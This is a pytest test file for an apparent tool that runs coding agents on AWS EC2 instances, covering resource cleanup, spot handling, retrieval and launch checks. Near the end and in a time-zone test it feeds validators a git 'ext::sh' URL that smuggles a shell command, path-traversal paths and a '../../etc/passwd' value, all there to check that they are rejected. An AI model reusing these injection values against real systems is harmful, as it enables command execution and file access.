                raise ClientError({"Error": {"Code": "ValidationError", "Message": "does not exist"}}, "DescribeStacks")
            return {"Stacks": [stacks[StackName]]}
        cfn = SimpleNamespace(describe_stacks=describe_stacks,
                              delete_stack=lambda StackName: calls.append(("delete-stack", {})) or stacks.clear())
        s3 = SimpleNamespace(get_paginator=lambda name: FakePaginator([{"Versions": [{"Key": "index.html",
                                                                                      "VersionId": "v1"}]}]),
                             delete_objects=record("empty-bucket"))
        clients = {"ec2": ec2, "kms": kms, "sts": sts, "cloudformation": cfn, "s3": s3}
        session = SimpleNamespace(region_name="eu-west-1", client=lambda name: clients[name])
        return layout, session, calls

    def instance(self, instance_id="i-0123456789abcdef0", state="stopped"):
        return {"InstanceId": instance_id, "State": {"Name": state}, "InstanceType": "t3.large", "VpcId": "vpc-1"}

    def test_nothing_goes_while_a_session_has_work_on_the_instance(self, tmp_path):
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status="launched", instance_id="i-0123456789abcdef0")
        layout, session, calls = self.account(tmp_path, [self.instance()], [
            {"VolumeId": "vol-1", "KmsKeyId": self.KEY_ARN, "State": "in-use"}], [state])
        found = {item.kind: item for item in remote_module.leftovers(layout, session)}
        assert not found["instance"].removable and "not brought back" in found["instance"].why_kept
        assert not found["endpoint"].removable and not found["security-group"].removable
        assert not found["disk-key"].removable and "vol-1" in found["disk-key"].why_kept
        kept = remote_module.clean_up(layout, session, say=lambda _: None)
        assert calls == [] and len(kept) == 4  # no companion's page in this account

    def test_an_instance_this_computer_did_not_start_stays(self, tmp_path):
        layout, session, calls = self.account(tmp_path, [self.instance("i-0fff000000000000f")])
        found = {item.kind: item for item in remote_module.leftovers(layout, session)}
        assert not found["instance"].removable and found["instance"].why_kept == "not started from this computer"
        assert not found["endpoint"].removable  # its VPC still has an instance

    def test_with_no_session_left_everything_goes(self, tmp_path):
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status="destroyed", instance_id="i-0123456789abcdef0",
                            endpoint_rule=["sg-0eee1111", "sg-0aaa"])
        layout, session, calls = self.account(tmp_path, [], [], [state])
        said = []
        kept = remote_module.clean_up(layout, session, say=said.append)
        done = [name for name, _ in calls]
        assert kept == []
        assert done == ["revoke-out", "delete-endpoint", "revoke-in", "delete-group", "delete-alias",
                        "schedule-deletion"], done
        assert dict(calls)["schedule-deletion"] == {"KeyId": "k1", "PendingWindowInDays": 7}
        assert remote_module.load_state(layout, state.id).endpoint_rule is None

    def test_what_set_up_made_goes_too(self, tmp_path):
        from cactus.remotesetup import load_record

        network = {"kind": "private", "vpc": "vpc-1", "igw": "igw-1", "public_subnet": "subnet-a", "subnet": "subnet-b",
                   "public_route_table": "rtb-a", "private_route_table": "rtb-b", "nat_kept": True}
        nat = {"NatGatewayId": "nat-1", "VpcId": "vpc-1", "NatGatewayAddresses": [{"AllocationId": "eipalloc-1"}]}
        ended = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status="destroyed", instance_id="i-0123456789abcdef0",
                            session_key="arn:aws:kms:eu-west-1:123456789012:key/s1")
        layout, session, calls = self.account(tmp_path, states=[ended], nats=[nat], record={
            "network": network, "image": {"id": "ami-1", "built_at": "2030-01-01T00:00:00+00:00"}})
        session.client("ec2").describe_nat_gateways = lambda **kw: {"NatGateways": [nat]}
        kinds = {item.kind for item in remote_module.leftovers(layout, session, "sandbox")}
        assert {"nat", "image", "network", "session-key"} <= kinds
        kept = remote_module.clean_up(layout, session, say=lambda _: None, profile="sandbox")
        done = [name for name, _ in calls]
        assert [k.kind for k in kept] == []
        for step in ("delete-nat", "release-eip", "deregister", "delete-snapshot", "delete-vpc"):
            assert step in done, (step, done)
        assert done.index("delete-endpoint") < done.index("delete-vpc")
        assert ("schedule-deletion", {"KeyId": "arn:aws:kms:eu-west-1:123456789012:key/s1",
                                      "PendingWindowInDays": 7}) in calls
        assert load_record(layout, "sandbox", "eu-west-1").get("image") is None
        assert remote_module.load_state(layout, ended.id).session_key is None

    def test_the_companions_page_goes_with_its_address(self, tmp_path):
        from cactus.remotesetup import PAGE_FILE, hosted_page

        layout, session, calls = self.account(tmp_path, companion=True)
        layout.channel.mkdir(parents=True, exist_ok=True)
        (layout.channel / PAGE_FILE).write_text(json.dumps({"url": self.PAGE, "account": "123456789012",
                                                            "region": "eu-west-1"}))
        found = {item.kind: item for item in remote_module.leftovers(layout, session)}
        assert found["companion"].removable and self.PAGE in found["companion"].detail
        remote_module.clean_up(layout, session, say=lambda _: None)
        done = [name for name, _ in calls]
        assert done.index("empty-bucket") < done.index("delete-stack") and hosted_page(layout) is None

    def test_the_companions_page_stays_while_a_session_runs(self, tmp_path):
        running = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                              region="eu-west-1", status="launched", instance_id="i-0123456789abcdef0")
        layout, session, calls = self.account(tmp_path, [self.instance()], states=[running], companion=True)
        found = {item.kind: item for item in remote_module.leftovers(layout, session)}
        assert not found["companion"].removable and "may still ask for a sign-in" in found["companion"].why_kept
        remote_module.clean_up(layout, session, say=lambda _: None)
        assert "delete-stack" not in [name for name, _ in calls]

    def test_a_key_this_computer_did_not_make_stays(self, tmp_path):
        layout, session, calls = self.account(tmp_path, remembered=False)
        found = {item.kind: item for item in remote_module.leftovers(layout, session)}
        assert not found["disk-key"].removable and found["disk-key"].cost == "about 1 USD a month"

    def test_after_the_last_session_what_remains_is_said(self, tmp_path):
        layout = Layout(base=tmp_path / ".cactus")
        last = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                           region="eu-west-1", status="destroyed", instance_id="i-0123456789abcdef0")
        last.save(layout)
        assert "Clean up" in remote_module.what_remains(layout, last)
        RemoteState(id="r20300101-000001-abcdef", workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1",
                    status="fetched", instance_id="i-0123456789abcdef1").save(layout)
        assert remote_module.what_remains(layout, last) is None


class TestPlanAndBundleDetails:
    def test_the_address_said_follows_the_subnet(self, monkeypatch):
        remote = RemoteConfig(profile="sandbox", subnet="subnet-0123abcd")
        assert remote_module.instance_address(remote) == "private address only"
        remote.public_subnet = True
        monkeypatch.setattr(remote_module, "aws_session", lambda *a: SimpleNamespace(client=lambda name: None))
        monkeypatch.setattr(remote_module, "check_subnet", lambda ec2, subnet, allowed: ("vpc-1", True))
        assert remote_module.instance_address(remote).startswith("a public address (a public subnet)")
        monkeypatch.setattr(remote_module, "check_subnet", lambda ec2, subnet, allowed: ("vpc-1", False))
        assert remote_module.instance_address(remote) == "private address only"

    def test_the_computers_time_zone(self, monkeypatch):
        monkeypatch.setenv("TZ", "Europe/Rome")
        assert remote_module.local_zone() == "Europe/Rome"
        monkeypatch.setenv("TZ", "../../etc/passwd")
        monkeypatch.setattr(remote_module.os.path, "realpath", lambda path: "/etc/localtime")
        assert re.fullmatch(r"[+-]\d{2}:\d{2}", remote_module.local_zone())

    def test_totp_is_on_once_an_authenticator_is_set_up(self):
        assert parse_channel({"type": "telegram"}).totp is None
        assert parse_channel({"type": "telegram"}).totp_on(True) and not parse_channel({}).totp_on(False)
        assert parse_channel({"totp": False}).totp_on(True) is False
        assert parse_channel({"totp": True}).totp_on(False) is True


def client_error(code, operation="DescribeInstances"):
    from botocore.exceptions import ClientError

    return ClientError({"Error": {"Code": code, "Message": code}}, operation)


def raises(error):
    def call(**kw):
        raise error
    return call


class TestInstanceStates:
    def test_an_instance_ec2_forgot_is_terminated_but_one_just_made_is_starting(self):
        """REMOTE-3, REMOTE-10: InvalidInstanceID.NotFound means gone, except right after RunInstances."""
        ec2 = SimpleNamespace(describe_instances=raises(client_error("InvalidInstanceID.NotFound")))
        assert remote_module.instance_state(ec2, "i-0123456789abcdef0") == "terminated"
        assert remote_module.starting_state(ec2, "i-0123456789abcdef0") == "pending"
        ec2 = SimpleNamespace(describe_instances=raises(client_error("RequestLimitExceeded")))
        with pytest.raises(Exception, match="RequestLimitExceeded"):
            remote_module.starting_state(ec2, "i-0123456789abcdef0")

    def test_the_spot_request_is_cancelled_or_nothing_is_terminated(self, layout):
        """REMOTE-7: only a request already gone is let be."""
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status=STATUS_LAUNCHED, instance_id="i-0123456789abcdef0",
                            spot_request="sir-0123abcd")
        state.save(layout)
        calls = []
        ec2 = SimpleNamespace(cancel_spot_instance_requests=raises(client_error("UnauthorizedOperation")),
                              terminate_instances=lambda **kw: calls.append("terminate"))
        with pytest.raises(Exception, match="UnauthorizedOperation"):
            remote_module.destroy(layout, state.id, session=SimpleNamespace(client=lambda name: ec2),
                                  say=lambda _: None)
        assert calls == [] and load_state(layout, state.id).status == STATUS_LAUNCHED
        ec2.cancel_spot_instance_requests = raises(client_error("InvalidSpotInstanceRequestID.NotFound"))
        remote_module.destroy(layout, state.id, session=SimpleNamespace(client=lambda name: ec2), say=lambda _: None)
        assert calls == ["terminate"] and load_state(layout, state.id).status == "destroyed"


class FakeConnection:
    """ssh to the instance, as `retrieve` uses it: each command recorded, the answers given."""

    commands: list = []
    answers: dict = {}

    def __init__(self, *args, **kwargs):
        pass

    def prepare(self):
        pass

    def forget_running(self):
        pass

    def ssh(self, command, stdin=None, timeout=600, check=True):
        FakeConnection.commands.append(command)
        for start, (code, out) in FakeConnection.answers.items():
            if command.startswith(start):
                return SimpleNamespace(returncode=code, stdout=out, stderr=b"")
        return SimpleNamespace(returncode=0, stdout=b"", stderr=b"")


class TestBringingBack:
    """retrieve: what it does to the instance before anything comes back."""

    def world(self, monkeypatch, layout, instance):
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w/proj", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status=STATUS_LAUNCHED, instance_id="i-0123456789abcdef0",
                            endpoint="eice-0123456789abcdef0")
        state.save(layout)
        calls = []
        ec2 = SimpleNamespace(describe_instances=lambda **kw: {"Reservations": [{"Instances": [instance]}]},
                              start_instances=lambda **kw: calls.append("start"))
        monkeypatch.setattr(remote_module, "check_tools", lambda: None)
        monkeypatch.setattr(remote_module, "aws_session", lambda profile, region: SimpleNamespace(
            client=lambda name: ec2))
        monkeypatch.setattr(remote_module, "check_user_data", lambda ec2, state: None)
        monkeypatch.setattr(remote_module, "other_ways_in", lambda connection: [])
        monkeypatch.setattr(remote_module, "Connection", FakeConnection)
        monkeypatch.setattr(remote_module, "destroy", lambda layout, remote_id, session=None, say=print:
                            calls.append(("destroy", remote_id)))
        FakeConnection.commands, FakeConnection.answers = [], {}
        return state, calls

    def test_a_running_session_is_left_with_no_time_limit_armed(self, monkeypatch, layout):
        """REMOTE-2: StillRunning comes before the fetch's `shutdown -h +60`."""
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "running"}})
        FakeConnection.answers = {"head -c": (0, b'{"status": "running"}'), "systemctl is-active": (0, b"")}
        with pytest.raises(remote_module.StillRunning):
            remote_module.retrieve(layout, state.id, stop_running=False, say=lambda _: None)
        assert not any("shutdown" in c for c in FakeConnection.commands), FakeConnection.commands

    def test_a_terminated_instance_releases_what_it_held(self, monkeypatch, layout):
        """REMOTE-3: its rule, key, bot and spot request go (destroy), and the error says its work is gone."""
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "terminated"}})
        with pytest.raises(RemoteError, match="its work is gone"):
            remote_module.retrieve(layout, state.id, stop_running=True, say=lambda _: None)
        assert calls == [("destroy", state.id)]

    def test_a_spot_interruption_is_not_started_by_hand(self, monkeypatch, layout):
        """REMOTE-6: only EC2 starts an interrupted spot instance again."""
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "stopped"},
                                                        "StateReason": {"Code": "Server.SpotInstanceShutdown"}})
        with pytest.raises(RemoteError, match="capacity returns"):
            remote_module.retrieve(layout, state.id, stop_running=True, say=lambda _: None)
        assert calls == []
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "stopped"},
                                                        "StateReason": {"Code": "Client.InstanceInitiatedShutdown"}})
        monkeypatch.setattr(remote_module, "wait_for", lambda *a, **kw: None)
        FakeConnection.answers = {"head -c": (0, b'{"status": "ended"}')}
        remote_module.retrieve(layout, state.id, stop_running=True, say=lambda _: None)
        assert calls[0] == "start"

    def test_an_instance_that_stops_while_it_is_reached_is_started_again(self, monkeypatch, layout):
        """A Bring back right after a run's end (ended from the phone): the instance stops a minute later, on the
        way. It is waited for and started again, once, rather than failing on "another way in"."""
        states = iter(["running", "stopping", "stopping", "stopped", "running"])
        instance = {"State": {"Name": "running"}}
        state, calls = self.world(monkeypatch, layout, instance)

        def describe(**kw):
            instance["State"] = {"Name": next(states, "running")}
            return {"Reservations": [{"Instances": [instance]}]}
        ec2 = SimpleNamespace(describe_instances=describe, start_instances=lambda **kw: calls.append("start"))
        monkeypatch.setattr(remote_module, "aws_session", lambda profile, region: SimpleNamespace(client=lambda n: ec2))
        monkeypatch.setattr(remote_module, "wait_for", lambda *a, **kw: None)
        checks = iter([["the check did not run"]])
        monkeypatch.setattr(remote_module, "other_ways_in", lambda connection: next(checks, []))
        FakeConnection.answers = {"head -c": (0, b'{"status": "ended"}')}
        said = []
        remote_module.retrieve(layout, state.id, stop_running=False, say=said.append)
        assert calls == ["start"]
        assert any("began to stop" in line for line in said), said

    def test_another_way_in_on_a_running_instance_is_not_retried(self, monkeypatch, layout):
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "running"}})
        monkeypatch.setattr(remote_module, "wait_for", lambda *a, **kw: None)
        monkeypatch.setattr(remote_module, "other_ways_in", lambda connection: ["other-keys"])
        with pytest.raises(RemoteError, match="another way in"):
            remote_module.retrieve(layout, state.id, stop_running=True, say=lambda _: None)
        assert calls == []

    def test_the_bot_is_released_before_the_state_says_fetched(self, monkeypatch, layout):
        """CHAN-5: until the release is done, no other start takes the bot (its state is still open)."""
        state, calls = self.world(monkeypatch, layout, {"State": {"Name": "running"}})
        state.bot_id, state.bot = 7, "cactus_s1_bot"
        state.save(layout)
        FakeConnection.answers = {"head -c": (0, b'{"status": "ended"}')}
        seen = []
        monkeypatch.setattr(remote_module, "release_bot", lambda layout, state, say: seen.append(
            load_state(layout, state.id).status))
        remote_module.retrieve(layout, state.id, stop_running=True, say=lambda _: None)
        assert seen == [STATUS_LAUNCHED] and load_state(layout, state.id).status == "fetched"


class TestEndpointRules:
    RULE = ["sg-0eee1111", "sg-0123456789abcdef0"]

    def state(self, layout, name, status, rule=None, profile="sandbox"):
        state = RemoteState(id=name, workspace="/w", ws_hash="h", profile=profile, region="eu-west-1", status=status,
                            endpoint="eice-0123456789abcdef0", endpoint_rule=list(rule) if rule else None)
        state.save(layout)
        return state

    def test_a_session_that_uses_anothers_rule_holds_it_too(self, layout):
        """REMOTE-1: the first session's end must not take the rule from under the second."""
        self.state(layout, "r20260101-100000-aaaaaa", "launched", self.RULE)
        second = self.state(layout, "r20260101-110000-bbbbbb", "launching")
        found = remote_module.Resources(subnet="subnet-1", vpc="vpc-1", security_group=self.RULE[1],
                                        endpoint="eice-0123456789abcdef0")
        assert remote_module.shared_endpoint_rule(layout, second, found) == self.RULE
        other = remote_module.Resources(subnet="subnet-1", vpc="vpc-1", security_group="sg-0fff",
                                        endpoint="eice-0123456789abcdef0")
        assert remote_module.shared_endpoint_rule(layout, second, other) is None

    def test_clean_up_leaves_a_rule_a_session_still_holds(self, layout):
        """REMOTE-1: an ended session's rule is the running one's too: forgotten here, not removed."""
        ended = self.state(layout, "r20260101-100000-aaaaaa", "destroyed", self.RULE)
        self.state(layout, "r20260101-110000-bbbbbb", "launched", self.RULE)
        assert remote_module._ended_holding(layout, "endpoint_rule", "sandbox", "eu-west-1") == [
            load_state(layout, ended.id)]
        assert remote_module._rule_held(layout, ended)

    def test_clean_up_keeps_a_rule_it_could_not_remove_and_another_accounts(self, tmp_path):
        """REMOTE-8: cleared only once removed; another profile's (another account) is not touched."""
        clean = TestCleanUp()
        mine = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                           region="eu-west-1", status="destroyed", endpoint_rule=list(self.RULE),
                           session_key="arn:aws:kms:eu-west-1:123456789012:key/s1")
        theirs = RemoteState(id="r20300101-000001-abcdef", workspace="/w", ws_hash="h", profile="other",
                             region="eu-west-1", status="destroyed", endpoint_rule=["sg-0ccc", "sg-0ddd"])
        layout, session, calls = clean.account(tmp_path, [], [], [mine, theirs])
        session.client("ec2").revoke_security_group_egress = raises(client_error("UnauthorizedOperation"))
        session.client("kms").schedule_key_deletion = raises(client_error("AccessDeniedException"))
        kept = remote_module.clean_up(layout, session, say=lambda _: None, profile="sandbox")
        assert "endpoint-rule" in [k.kind for k in kept]
        assert load_state(layout, mine.id).endpoint_rule == self.RULE  # still there: the next Clean up tries again
        assert load_state(layout, theirs.id).endpoint_rule == ["sg-0ccc", "sg-0ddd"]
        assert not any(i.id == "sg-0ccc" for i in remote_module.leftovers(layout, session, "sandbox"))

    def test_clean_up_cancels_the_spot_request_in_the_same_attempt(self, tmp_path):
        """REMOTE-7: a request it could not cancel: the instance is not terminated, and stays listed."""
        clean = TestCleanUp()
        state = RemoteState(id="r20300101-000000-abcdef", workspace="/w", ws_hash="h", profile="sandbox",
                            region="eu-west-1", status="destroyed", instance_id="i-0123456789abcdef0",
                            spot_request="sir-1")
        layout, session, calls = clean.account(tmp_path, [clean.instance()], [], [state])
        session.client("ec2").cancel_spot_instance_requests = raises(client_error("UnauthorizedOperation"))
        kept = remote_module.clean_up(layout, session, say=lambda _: None, profile="sandbox")
        assert "terminate" not in [name for name, _ in calls]
        assert any(k.kind == "instance" and "UnauthorizedOperation" in k.why_kept for k in kept)

    def test_a_rule_added_by_a_start_that_fails_is_taken_back(self):
        """REMOTE-11: nobody would know of it otherwise."""
        revoked = []
        endpoint = {"InstanceConnectEndpointId": "eice-0123456789abcdef0", "State": "create-complete",
                    "SecurityGroupIds": ["sg-0eee1111"]}
        failed = dict(endpoint, State="create-failed", StateMessage="no")
        answers = iter([{"InstanceConnectEndpoints": [endpoint]}, {"InstanceConnectEndpoints": [failed]}])
        ec2 = SimpleNamespace(
            describe_instance_connect_endpoints=lambda **kw: next(answers),
            describe_security_groups=lambda **kw: {"SecurityGroups": [{"GroupId": "sg-0eee1111",
                                                                       "IpPermissionsEgress": []}]}
            if kw.get("GroupIds") else {"SecurityGroups": []},
            describe_subnets=lambda **kw: {"Subnets": [{"CidrBlock": "10.0.1.0/24"}]},
            authorize_security_group_egress=lambda **kw: None,
            revoke_security_group_egress=lambda **kw: revoked.append(kw["GroupId"]))
        with pytest.raises(RemoteError, match="could not be made"):
            remote_module.instance_connect_endpoint(ec2, "vpc-1", "subnet-1", "sg-0123456789abcdef0",
                                                    say=lambda _: None, sleep=lambda _: None)
        assert revoked == ["sg-0eee1111"]
        revoked.clear()
        answers = iter([{"InstanceConnectEndpoints": [endpoint]}, {"InstanceConnectEndpoints": [endpoint]}])
        config = Config._from_dict({"remote": {"profile": "sandbox", "subnet": "subnet-0123abcd",
                                               "security_group": "sg-0123456789abcdef0"}})
        ec2.describe_route_tables = lambda **kw: {"RouteTables": [{"Routes": [
            {"DestinationCidrBlock": "0.0.0.0/0", "NatGatewayId": "nat-1"}]}]}
        subnets = ec2.describe_subnets
        ec2.describe_subnets = lambda **kw: {"Subnets": [{"VpcId": "vpc-1", **subnets()["Subnets"][0]}]}
        ec2.describe_security_groups = lambda **kw: {"SecurityGroups": [
            {"GroupId": kw["GroupIds"][0], "IpPermissionsEgress": [],
             "IpPermissions": [{"IpProtocol": "-1", "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}]}]} \
            if kw.get("GroupIds") else {"SecurityGroups": []}
        with pytest.raises(RemoteError, match="lets in more than SSH"):  # the user's group: refused after the rule
            remote_module.resources(SimpleNamespace(client=lambda name: ec2), config, say=lambda _: None)
        assert revoked == ["sg-0eee1111"]


class TestDeadStarts:
    """REMOTE-4: a start killed on this computer leaves no state launching for ever."""

    def test_a_start_that_died_is_failed_and_releases_what_it_held(self, layout, monkeypatch):
        released = []
        monkeypatch.setattr(remote_module, "release_bot", lambda layout, state, say: released.append(state.id))
        dead = RemoteState(id="r20300101-000000-aaaaaa", workspace="/w", ws_hash="h", profile="sandbox",
                           region="eu-west-1", bot_id=7)
        dead.save(layout)
        live = RemoteState(id="r20300101-000000-bbbbbb", workspace="/w", ws_hash="h", profile="sandbox",
                           region="eu-west-1", bot_id=8)
        held = remote_module.hold_launch(layout, live.id)
        live.save(layout)
        with_instance = RemoteState(id="r20300101-000000-cccccc", workspace="/w", ws_hash="h", profile="sandbox",
                                    region="eu-west-1", instance_id="i-0123456789abcdef0")
        with_instance.save(layout)
        try:
            remote_module.reap_launches(layout, say=lambda _: None)
            assert load_state(layout, live.id).status == "launching"  # its start runs
        finally:
            held.close()
        assert released == [dead.id] and load_state(layout, dead.id).status == "failed"
        kept = load_state(layout, with_instance.id)
        assert kept.status == "launching" and "bring it back" in kept.error  # an instance: the user decides
        assert remote_module.launcher_gone(layout, load_state(layout, live.id))  # its start is over now


class TestTheBootstrap:
    def test_the_time_limit_comes_first(self):
        """REMOTE-5: whatever fails after it, the instance stops at its time limit."""
        script = bootstrap_script(120)
        assert script.index("shutdown -h +120") < script.index("systemctl disable --now snap.amazon-ssm-agent")
        assert script.index("trap ") < script.index("/etc/cactus-deadline")


class TestTheStart:
    """launch, with AWS and the instance faked: what happens around the user's yes and before anything is sent."""

    RULE = ["sg-0eee1111", "sg-0123456789abcdef0"]

    def world(self, monkeypatch, layout, tmp_path, ways_in=()):
        from cactus import diskkey, remotesetup, shadow

        workspace = tmp_path / "proj"
        workspace.mkdir()
        events = []
        the_plan = remote_module.Plan(remote_id="r20300101-000000-abcdef", workspace=workspace, ws_hash="h",
                                      profiles=[], lines=["a plan line"], folder=[], git=True)
        monkeypatch.setattr(remote_module, "plan", lambda config, layout, workspace, *a: events.append("plan") or the_plan)
        monkeypatch.setattr(shadow, "ShadowRepo", lambda *a: SimpleNamespace(
            git_dir="/s", snapshot=lambda *a, **kw: events.append("snapshot") or SimpleNamespace(
                commit="c" * 40, nested_repos=[], nested_left=[])))
        ec2 = SimpleNamespace()
        sts = SimpleNamespace(get_caller_identity=lambda: {"Account": "123456789012"})
        session = SimpleNamespace(region_name="eu-west-1", client=lambda name: {"ec2": ec2, "sts": sts}[name])
        monkeypatch.setattr(remote_module, "aws_session", lambda profile, region: session)
        monkeypatch.setattr(remotesetup, "load_record", lambda *a: {})
        monkeypatch.setattr(remotesetup, "usable_image", lambda *a, **k: None)
        monkeypatch.setattr(remote_module, "resources", lambda *a, **kw: remote_module.Resources(
            subnet="subnet-0123abcd", vpc="vpc-1", security_group=self.RULE[1], endpoint="eice-0123456789abcdef0"))
        monkeypatch.setattr(diskkey, "disk_key", lambda *a, **kw: (None, False))
        monkeypatch.setattr(remote_module, "instance_architecture", lambda *a: "amd64")
        monkeypatch.setattr(remote_module, "session_key", lambda directory: "ssh-ed25519 AAAA")
        monkeypatch.setattr(remote_module, "profile_identities", lambda profiles: {})
        monkeypatch.setattr(remote_module, "lease_bot", lambda *a: None)
        monkeypatch.setattr(remote_module, "prepare_bundle", lambda *a, **kw: Bundle(
            public=tmp_path / "p", secret=tmp_path / "s", data={"ends_by": "2030-01-01T00:00:00+00:00"}))

        def launched(*a, **kw):
            state = load_state(layout, the_plan.remote_id)
            events.append(("launching", remote_module.launcher_gone(layout, state), state.endpoint_rule))
            return "i-0123456789abcdef0"
        monkeypatch.setattr(remote_module, "launch_instance", launched)
        monkeypatch.setattr(remote_module, "spot_request_of", lambda *a: None)
        monkeypatch.setattr(remote_module, "wait_for", lambda *a, **kw: None)
        monkeypatch.setattr(remote_module, "Connection", FakeConnection)
        monkeypatch.setattr(remote_module, "other_ways_in", lambda connection: list(ways_in))
        monkeypatch.setattr(remote_module, "upload", lambda *a: events.append("upload"))
        monkeypatch.setattr(remote_module, "destroy", lambda layout, remote_id, session=None, say=print:
                            events.append(("destroy", remote_id)))
        return workspace, events, the_plan

    def config(self):
        return Config._from_dict({"agent": "claude-code", "remote": {"profile": "sandbox", "region": "eu-west-1"}})

    def test_an_instance_that_got_nothing_is_terminated_at_once(self, monkeypatch, layout, tmp_path):
        """REMOTE-5: a failure before the first upload leaves nothing of the user's: no instance left waiting."""
        workspace, events, the_plan = self.world(monkeypatch, layout, tmp_path, ways_in=["agent-running"])
        RemoteState(id="r20300101-000000-aaaaaa", workspace="/w", ws_hash="h", profile="sandbox", region="eu-west-1",
                    status="launched", endpoint="eice-0123456789abcdef0", endpoint_rule=list(self.RULE)).save(layout)
        long_task = "fix it " * 100
        with pytest.raises(RemoteError, match="another way in"):
            remote_module.launch(self.config(), layout, workspace, long_task, {"permissions": ["dev"]},
                                 confirm_send=lambda plan: True, say=lambda _: None)
        assert ("destroy", the_plan.remote_id) in events and "upload" not in events
        # What "Edit and start again" opens: the options it was started with, the whole task included.
        recorded = load_state(layout, the_plan.remote_id).start_options
        assert recorded == {"permissions": ["dev"], "remote": True, "task": long_task.strip(), "template": None}
        # REMOTE-4: its start held its lock while it ran; REMOTE-1: it holds the other session's rule too.
        assert ("launching", False, self.RULE) in events
        assert remote_module.launcher_gone(layout, load_state(layout, the_plan.remote_id))

    def test_the_local_session_is_stopped_only_once_the_user_said_yes(self, monkeypatch, layout, tmp_path):
        """CORE-3: the plan's checks and the question first; the stop (carry_on) after."""
        workspace, events, the_plan = self.world(monkeypatch, layout, tmp_path, ways_in=["x"])
        handoff = remote_module.Handoff(agent="claude-code", thread_id="0" * 36, files=[])

        def carry_on():
            events.append("stopped")
            return handoff
        with pytest.raises(RemoteError, match="aborted"):
            remote_module.launch(self.config(), layout, workspace, "task", {}, confirm_send=lambda plan: False,
                                 say=lambda _: None, carry_on=carry_on)
        assert events == ["plan"]
        with pytest.raises(RemoteError):
            remote_module.launch(self.config(), layout, workspace, "task", {}, confirm_send=lambda plan: True,
                                 say=lambda _: None, carry_on=carry_on)
        assert events[1:4] == ["plan", "stopped", "snapshot"]

    def test_a_new_folder_stand_in_lives_until_the_snapshot_is_pushed(self, monkeypatch, layout, tmp_path):
        """git runs in an empty stand-in for a new folder: it must still exist when the snapshot goes to the instance."""
        from cactus import shadow

        workspace, events, the_plan = self.world(monkeypatch, layout, tmp_path)
        seen = []

        class Repo:
            def __init__(self, git_dir, worktree):
                self.git_dir, self.worktree = git_dir, worktree

            def empty_snapshot(self, ref, message):
                return SimpleNamespace(commit="e" * 40)

            def git(self, *args, **kwargs):
                seen.append((args[0], Path(self.worktree).is_dir()))
                raise RuntimeError("stop here")

        monkeypatch.setattr(shadow, "ShadowRepo", Repo)
        monkeypatch.setattr(FakeConnection, "url", lambda self, path: f"ssh://x{path}", raising=False)
        monkeypatch.setattr(FakeConnection, "git_env", lambda self: {}, raising=False)
        with pytest.raises(RuntimeError, match="stop here"):
            remote_module.launch(self.config(), layout, tmp_path / "new-one", "task", {}, confirm_send=lambda plan: True,
                                 say=lambda _: None, new_folder=True)
        assert seen == [("push", True)]
        assert not any(p.name.startswith("cactus-new-folder-") for p in Path(tempfile.gettempdir()).iterdir()
                       if p.stat().st_mtime > time.time() - 5)


def test_the_plan_names_the_repositories_inside_the_folder(tmp_path):
    """Their files go; one on a branch with its history (secrets warned of), one with no commit as files only."""
    import subprocess

    from cactus.remote import describe_folder, nested_history_plan
    from cactus.shadow import SEND_MAX_NESTED_REPOS, ShadowRepo

    def git(where, *args):
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-C", str(where), *args],
                       check=True, capture_output=True)

    work = tmp_path / "work"
    (work / "lib").mkdir(parents=True)
    git(work / "lib", "init", "-q", "-b", "main")
    (work / "lib" / ".env").write_text("TOKEN=x\n")
    git(work / "lib", "add", "-f", ".env")
    git(work / "lib", "commit", "-qm", "oops")
    (work / "lib" / ".env").unlink()
    (work / "lib" / "code.py").write_text("x\n")
    (work / "empty").mkdir()
    git(work / "empty", "init", "-q")
    (work / "empty" / "a").write_text("a\n")
    shadow = ShadowRepo(tmp_path / "shadow.git", work)
    shadow.ensure()
    _tree, snapshot = shadow._tree_of_folder(work, nested=True, max_repos=SEND_MAX_NESTED_REPOS)
    folder = describe_folder(snapshot)
    assert any(line.startswith("Repositories inside it, their files included: ") for line in folder)
    found = nested_history_plan(SimpleNamespace(git_history=True), shadow, work, snapshot, folder)
    assert [(path, branch.branch) for path, branch in found] == [("lib", "main")]
    text = "\n".join(folder)
    assert "Repository lib: main at" in text and "WARNING: the history of lib" in text and ".env" in text
    assert "Repository empty: its files only (the branch has no commit yet)" in text
    assert nested_history_plan(SimpleNamespace(git_history=False), shadow, work, snapshot, []) == []


def test_the_instances_account_of_the_agents_clones_is_checked():
    """nested_repos: the instance's writing; only plain paths, branch names and acceptable URLs are kept."""
    from cactus.remote import nested_repos

    reported = [{"path": "tool", "index": 0, "branch": "main", "url": "https://github.com/acme/tool.git"},
                {"path": "sub/lib", "index": 1, "branch": "fix/a", "url": "ext::sh -c touch% /tmp/x"},
                {"path": "../out", "index": 2, "branch": "main"},
                {"path": "a/.git/hooks", "index": 3, "branch": "main"},
                {"path": "ok", "index": 0, "branch": "main"},  # an index taken already
                {"path": "ok", "index": True, "branch": "main"},
                {"path": "ok", "index": 4, "branch": "-x"}, "junk"]
    assert nested_repos(reported) == [
        {"path": "tool", "index": 0, "branch": "main", "url": "https://github.com/acme/tool.git"},
        {"path": "sub/lib", "index": 1, "branch": "fix/a", "url": None}]
    assert nested_repos("not a list") == []
